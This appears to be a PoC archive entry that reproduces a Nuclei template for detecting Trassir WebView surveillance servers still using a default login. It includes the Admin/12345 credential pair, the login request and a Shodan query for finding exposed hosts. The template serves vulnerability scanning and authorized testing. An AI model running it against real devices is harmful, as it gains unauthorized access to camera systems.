---
title: 'trassir-default-login: Trassir WebView Default Login - Detect'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Trassir
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/trassir/trassir-default-login.yaml
biupoc_url: https://poc.biu.life/ti/1Gw3_7J2GnzleGHJ1DYyjFVq3HHQj8xA4y3626b-sA1XifmzWi_ZGxaOpNoEms84EPn9T3MpL2DQlSVGLpG6G3o-u0MILptmWw
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/trassir/trassir-default-login.yaml
- https://s4e.io/tools/trassir-webview-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/trassir/trassir-default-login.yaml
- https://trassir.com/software-updates/manual/setup-signin.html
- https://trassir.com/software-updates/manual/setup-web-server.html
---

# trassir-default-login: Trassir WebView Default Login - Detect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1Gw3_7J2GnzleGHJ1DYyjFVq3HHQj8xA4y3626b-sA1XifmzWi_ZGxaOpNoEms84EPn9T3MpL2DQlSVGLpG6G3o-u0MILptmWw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Trassir
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Trassir WebView contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: trassir-default-login

info:
  name: Trassir WebView Default Login - Detect
  author: gtrrnr,metascan
  severity: high
  description: |
    Trassir WebView contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://confluence.trassir.com/display/TKB/How+to+reset+the+administrator+password+on+the+TRASSIR+NVR
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"Trassir Webview"
  tags: default-login,trassir,webview,vuln

http:
  - raw:
      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}

        username={{username}}&password={{password}}

    attack: clusterbomb
    payloads:
      username:
        - Admin
      password:
        - 12345
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"success" :'
          - '"sid" :'
        condition: and
        case-insensitive: true

      - type: word
        part: header
        words:
          - 'application/json'

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100d92212542fc556429fc9b07d2478665064bc7a67bc2649a6e03ac5fcad8ca0b5022100b4c3ece681f893de1afce5823cdbcebbf3667c76399530914f599fb377255de6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_trassir-default-login-trassir-webview-default-login-detect.yaml`](../../pocs/2025/2025_trassir-default-login-trassir-webview-default-login-detect.yaml)


## 参考链接

- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/trassir/trassir-default-login.yaml
- https://s4e.io/tools/trassir-webview-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/trassir/trassir-default-login.yaml
- https://trassir.com/software-updates/manual/setup-signin.html
- https://trassir.com/software-updates/manual/setup-web-server.html
